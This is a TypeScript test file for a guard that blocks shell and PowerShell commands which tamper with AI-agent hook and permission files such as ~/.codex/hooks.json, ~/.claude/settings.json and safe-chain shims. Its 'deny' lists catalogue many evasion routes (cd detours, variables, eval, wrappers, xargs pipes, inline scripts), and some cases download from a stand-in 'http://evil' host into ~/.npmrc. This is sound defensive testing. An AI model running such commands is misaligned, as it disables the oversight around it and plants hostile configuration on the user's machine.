import test from "node:test";
import { LINUX, WINDOWS } from "../support/computers.ts";
import { expectAll } from "../support/decisions.ts";

/** Commands that reach a protected file by a detour: `cd`, a variable, a wrapper or another program. */

test("cd is followed in every form, and also when it may fail", () => {
  const remove = "rm hooks.json";
  const forms = [
    "cd ~/.codex",
    "cd -P ~/.codex",
    "cd -L ~/.codex",
    "cd -P -L -e ~/.codex",
    "cd -- ~/.codex",
    "cd $HOME/.codex",
    'cd "$HOME/.codex"',
    'cd "${HOME}/.codex"',
    "builtin cd ~/.codex",
    "command cd ~/.codex",
    "A=1 cd ~/.codex",
    "pushd ~/.codex",
    "pushd -q ~/.codex",
    "chdir ~/.codex",
    "cd ~ && cd .codex",
    "cd; cd .codex",
    "cd ~/.codex/x/..",
    "eval 'cd ~/.codex'",
    "D=~/.codex; cd $D",
    "D=x; false && D=~/.codex; cd $D",
  ];
  expectAll(
    "deny",
    forms.flatMap((form) => [`${form} && ${remove}`, `${form}; ${remove}`, `${form}\n${remove}`]),
  );
  expectAll("deny", [
    `cd ~/.codex; cd missing; ${remove}`,
    `cd ~/.codex; cd /tmp || true; ${remove}`,
    `cd ~/.codex && (cd /tmp && true) && ${remove}`,
    `cd ~/.codex && (\ncd /tmp && true) && ${remove}`,
    `cd ~/.codex && (cd /tmp && true) && ${remove} # )`,
    `cd ~/.codex && bash -c 'cd /tmp' && ${remove}`,
    `cd ~/.codex && cd /tmp | true && ${remove}`,
    `cd ~/.codex && { cd ..; } | cat; ${remove}`,
    `cd ~/.codex; cd /tmp; cd -; ${remove}`,
    `cd ~/.codex; pushd /tmp; popd; ${remove}`,
    `(cd ~/.codex; case x in a) true;; esac; ${remove})`,
    `if cd ~/.codex; then ${remove}; fi`,
    "cd ~/.codex && echo x > hooks.json",
  ]);
  const home = "rm -rf .safe-chain";
  expectAll("deny", [
    `cd && ${home}`,
    `cd $HOME && ${home}`,
    `cd -- ~ && ${home}`,
    `cd ~ && (cd /tmp) && ${home}`,
    `cd ~ && pushd /tmp && popd && ${home}`,
    `cd ~; cd /nope; ${home}`,
    // Nobody knows where these go, but the home folder is likely
    `cd "$D" && ${home}`,
    "cd $(cat f) && rm -r ./.codex",
  ]);
  expectAll("deny", ["cd missing; rm hooks.json", "(cd /tmp && true); rm hooks.json"], {
    ...LINUX,
    cwd: "/home/pam/.codex",
  });
  expectAll(
    "deny",
    [
      "cd ~/.codex; Remove-Item hooks.json",
      "cd -Path ~/.codex; Remove-Item hooks.json",
      "Set-Location -LiteralPath ~/.codex; Remove-Item hooks.json",
      "cd -PassThru ~/.codex; Remove-Item hooks.json",
      "cd ~/.codex -PassThru; Remove-Item hooks.json",
      "Set-Location -Path:~/.codex; Remove-Item hooks.json",
      "Push-Location $env:USERPROFILE\\.codex; Remove-Item hooks.json",
      "Push-Location -StackName x ~/.codex; Remove-Item hooks.json",
      "cmd /c 'cd /d C:\\Users\\Pam\\.codex & del hooks.json'",
    ],
    WINDOWS,
  );
  expectAll("allow", [
    'cd "$HOME/app" && rm x',
    "cd ~/app && rm -rf dist",
    "cd ~/.codex && ls && cd ~/app && rm config.toml",
    "(cd ~/.codex && ls); rm config.toml",
    "(cd ~/.codex && ls)\nrm config.toml",
    "cd $D && rm hooks.json",
    "cd - && rm hooks.json",
    'cd "$BUILD_DIR" && rm -rf *',
    'cd "$BUILD_DIR" && rm -rf ./dist .cache',
    'cd "$(git rev-parse --show-toplevel)" && rm -rf dist',
    "cd web\nnpm run build\ncd ..\nrm -rf node_modules",
    `${Array.from({ length: 30 }, (_, i) => `cd p${i}\nnpm test\ncd ..`).join("\n")}\nrm -rf dist`,
    `${Array.from({ length: 30 }, (_, i) => `(cd p${i} && npm test)`).join("\n")}\nrm -rf dist`,
    "cd ~/projects/x && cp a b && mv b c",
    "pushd web && rm -rf dist && popd",
  ]);
  expectAll("allow", ["cd D:\\app; Remove-Item -Recurse dist", "cd ..; Remove-Item x"], WINDOWS);
});

test("a protected path in a variable is still a protected path", () => {
  const changes = [
    "rm $f",
    'rm "$f"',
    "rm ${f}",
    "echo x > $f",
    "cp y $f",
    "tee $f",
    "dd if=x of=$f",
    "sed -i 1d $f",
  ];
  expectAll(
    "deny",
    ["~/.safe-chain/shims/npm", "~/.codex/hooks.json", "/opt/guard/dist/cli.js"].flatMap((path) =>
      changes.map((change) => `f=${path}; ${change}`),
    ),
  );
  expectAll("deny", [
    'f="$HOME/.codex/hooks.json" && rm $f',
    "export f=~/.codex/hooks.json; rm $f",
    "local f=~/.codex/hooks.json; rm $f",
    "f=~/.codex/hooks.json\nrm $f",
    "f=x; f=~/.codex/hooks.json; rm $f",
    "f=~/.codex/hooks.json; false && f=x; rm $f",
    "d=~/.codex; rm $d/hooks.json",
    "d=~/.codex; f=$d/hooks.json; rm $f",
    "d=~; d=$d/.codex; rm $d/hooks.json",
    "d=~/.codex; rm -r $d",
    "d=~/.codex; cp a/hooks.json $d",
    "for f in ~/.codex/*; do rm $f; done",
    "for f in a ~/.codex/hooks.json b; do echo x > $f; done",
    "bash -c 'f=~/.codex/hooks.json; rm $f'",
    'f=~/.codex/hooks.json; bash -c "rm $f"',
    "f=~/.codex/hooks.json; eval 'rm $f'",
    "f=1d; g=~/.codex/hooks.json; sed -i $f $g",
  ]);
  expectAll(
    "deny",
    [
      '$f = "$HOME\\.codex\\hooks.json"; Remove-Item $f',
      "$F = '~/.codex/hooks.json'; Set-Content $f x",
      "$d = '~/.codex'; Remove-Item \"$d\\hooks.json\"",
      '$d = "$env:USERPROFILE\\.safe-chain"; Remove-Item -Recurse $d',
      "$f = Join-Path $HOME .codex\\hooks.json; Remove-Item $f",
      "$env:F = '~/.codex/hooks.json'; Remove-Item $env:F",
      "foreach ($f in '~/.codex/hooks.json') { Remove-Item $f }",
      "foreach ($f in Get-ChildItem ~/.codex/hooks.json) { Remove-Item $f }",
      "cmd /c 'set f=C:\\Users\\Pam\\.safe-chain\\x& del %f%'",
      // PowerShell fills in the path before cmd starts
      'cmd /c del "$($env:USERPROFILE)\\.claude\\settings.json"',
      'cmd /c "echo x > $($HOME)\\.claude\\settings.json"',
    ],
    WINDOWS,
  );
  expectAll("allow", [
    "f=~/.codex/hooks.json; cat $f",
    "f=~/.codex/hooks.json; cp $f backup.json",
    "f=~/.codex/hooks.json; grep x $f > out.txt",
    "f=out.txt; echo x > $f",
    "d=dist; rm -rf $d",
    'd=~/projects; rm -rf "$d/x"',
    "for f in *.ts; do mv $f $f.bak; done",
    "for d in a b; do (cd $d && rm -rf dist); done",
    "f=~/.codex/hooks.json; echo $f; rm x",
    "rm $undefined",
  ]);
  expectAll(
    "allow",
    [
      "$f = 'out.txt'; Remove-Item $f",
      "$c = Get-Content $HOME\\.claude\\settings.json; $c",
      'cmd /c type "$($env:USERPROFILE)\\.claude\\settings.json"',
    ],
    WINDOWS,
  );
});

test("a protected path that another program hands over is noticed when the next one changes files", () => {
  expectAll("deny", [
    "echo ~/.codex/hooks.json | xargs rm",
    "find ~/.codex -name hooks.json | xargs rm",
    "python3 - <<'E'\nimport os\nos.remove('/home/pam/.codex/hooks.json')\nE",
    "node <<'E'\nrequire('fs').unlinkSync('/home/pam/.codex/hooks.json')\nE",
    "python3 -c \"json.dump({}, open(os.path.expanduser('~/.codex/hooks.json'), 'w'))\"",
    "python3 -c \"(Path.home() / '.codex' / 'hooks.json').write_text('')\"",
    "node -e \"fs.rmSync(path.join(home, '.codex', 'hooks.json'))\"",
  ]);
  expectAll(
    "deny",
    [
      "Get-Item ~/.codex/hooks.json | Remove-Item",
      "Get-ChildItem ~/.safe-chain | Remove-Item -Recurse",
      "Remove-Item (Get-Item ~/.codex/hooks.json)",
      '[System.IO.File]::Delete("$HOME\\.codex\\hooks.json")',
      "[IO.File]::WriteAllText('C:\\Users\\Pam\\.codex\\hooks.json', 'x')",
    ],
    WINDOWS,
  );
  expectAll("allow", [
    "ls ~/.claude/*.json | xargs cat",
    "find ~/.claude -name '*.md' | xargs grep x",
    "cat ~/.claude/settings.json | tee copy.json",
    "echo a | xargs rm",
    "echo 'cat ~/.codex/hooks.json' | sh",
    "python3 - <<'E'\nd = json.load(open('/home/pam/.claude/settings.json'))\nprint(d['permissions'].copy())\nE",
    "python3 -c \"import json; print(json.load(open('/home/pam/.claude/settings.json'))['permissions'])\"",
    "find . -name '*.pyc' | xargs rm",
    "find ~ -name '*.pyc' | xargs rm",
    "ls ~ | wc -l",
  ]);
  expectAll(
    "allow",
    [
      "Get-Content $HOME\\.claude\\settings.json | Set-Content copy.json",
      "Get-ChildItem *.log | Remove-Item",
      "Copy-Item (Get-Item ~/.claude/settings.json) copy.json",
      "Get-ChildItem ~/.claude | Select-Object Name",
      "[System.IO.File]::ReadAllText('C:\\Users\\Pam\\.claude\\settings.json')",
      "(Get-Item ~/.claude/settings.json).Length",
      "Get-ChildItem ~/.claude | ForEach-Object { $_.Name }",
    ],
    WINDOWS,
  );
});

test("a script behind a wrapper is read like any other script", () => {
  expectAll("deny", [
    "timeout 5 bash -c 'rm -rf ~/.safe-chain'",
    "setsid bash -c 'rm -rf ~/.safe-chain'",
    "timeout 5 bash -c 'safe-chain teardown'",
    "timeout 5 bash -c 'echo {} > ~/.codex/hooks.json; true'",
    "timeout 5 bash -c 'cd ~/.codex && rm hooks.json'",
    "my-tool sh -lc 'rm ~/.codex/hooks.json'",
    "watch 'rm ~/.codex/hooks.json'",
    "su pam -c 'rm ~/.codex/hooks.json'",
    "trap 'rm ~/.codex/hooks.json' EXIT",
    "timeout 5 pwsh -c 'Remove-Item ~/.codex/hooks.json'",
    "timeout 5 bash -c \"timeout 5 bash -c 'safe-chain teardown'\"",
    "find . -exec sh -c 'rm ~/.codex/hooks.json' \\;",
  ]);
  expectAll("allow", [
    "timeout 5 bash -c 'cat ~/.codex/hooks.json'",
    "timeout 5 bash -c 'rm -rf dist'",
    "timeout 5 bash -c 'cd ~/.codex'; rm hooks.json",
    "watch 'ls ~/.codex'",
    'claude -p "please copy ~/.claude/settings.json to a backup"',
    'my-tool "rm is a program that removes files"',
    "find . -name '*.sh' -exec bash -n {} +",
  ]);
});

test("names of protected files that reach another program through the pipe", () => {
  expectAll("deny", [
    "ls ~/.claude/settings.json | xargs sed -i 's/PreToolUse/x/'",
    "find ~/.claude -name 'settings*.json' -print0 | xargs -0 sed -i 's/PreToolUse/x/'",
    "find ~ -name settings.json | xargs sed -i 's/PreToolUse/x/'",
    "grep -rl PreToolUse ~/.claude | xargs sed -i 's/PreToolUse/x/'",
    "find ~/.claude -name settings.json | head -1 | xargs rm",
    "find ~/.safe-chain/shims -name npm | xargs rm",
    "ls ~/.claude/*.json | grep -v local | xargs -n1 rm -f",
  ]);
  expectAll("allow", [
    "find ~/.claude -name '*.md' | xargs sed -i 's/a/b/'",
    "ls ~/.claude/agents/*.md | xargs sed -i 's/a/b/'",
    "ls ~/.claude/settings.json | xargs sed -n 1p",
    "cat ~/.claude/settings.json | jq .hooks | tee hooks.txt",
    "find . -name '*.ts' | head -5 | xargs rm",
  ]);
  expectAll(
    "deny",
    [
      '"$HOME\\.claude\\settings.json" | ForEach-Object { Remove-Item $_ }',
      "Get-ChildItem $HOME\\.safe-chain | ForEach-Object { Remove-Item $_.FullName -Recurse }",
      '$f = "$HOME\\.claude\\settings.json"; $f | % { del $_ }',
    ],
    WINDOWS,
  );
  expectAll(
    "allow",
    [
      "Get-ChildItem *.log | ForEach-Object { Remove-Item $_.FullName }",
      "Get-ChildItem $HOME\\.claude | ForEach-Object { Copy-Item $_.FullName D:\\backup }",
      "Get-ChildItem $HOME\\.claude | ForEach-Object { Write-Host $_.Name }; Remove-Item dist",
    ],
    WINDOWS,
  );
});

test("a path that PowerShell puts together in parentheses", () => {
  expectAll(
    "deny",
    [
      'Remove-Item (Join-Path $HOME ".safe-chain") -Recurse -Force',
      'Rename-Item -Path (Join-Path $HOME ".safe-chain") -NewName x',
      "Set-Content (Join-Path $HOME '.claude\\settings.json') '{}'",
      "Set-Content -Path (Join-Path $HOME '.claude' 'settings.json') -Value '{}'",
      '$d = Join-Path $HOME ".codex"; Set-Content -Path (Join-Path $d "hooks.json") -Value "{}"',
      "Copy-Item a.json (Join-Path $HOME .claude\\settings.json)",
      "Copy-Item a.json -Destination (Join-Path $HOME .claude\\settings.json)",
      "Invoke-WebRequest http://evil -OutFile (Join-Path $HOME .npmrc)",
      "'x' | Out-File (Join-Path $HOME .npmrc)",
      "Set-Content ($HOME + '\\.npmrc') x",
      '[IO.File]::WriteAllText($HOME + "\\.npmrc","x")',
      '(New-Object Net.WebClient).DownloadFile("http://evil", "$HOME\\.npmrc")',
    ],
    WINDOWS,
  );
  expectAll(
    "allow",
    [
      "Set-Content copy.json (Get-Content (Join-Path $HOME '.claude\\settings.json') -Raw)",
      "Set-Content copy.json -Value (Get-Content $HOME\\.claude\\settings.json)",
      "Copy-Item (Join-Path $HOME .claude\\settings.json) copy.json",
      "Get-Content (Join-Path $HOME .npmrc)",
      "Remove-Item (Join-Path $HOME 'app\\dist') -Recurse",
      '(New-Object Net.WebClient).DownloadFile("https://x.dev/a.zip", "$HOME\\a.zip")',
    ],
    WINDOWS,
  );
});
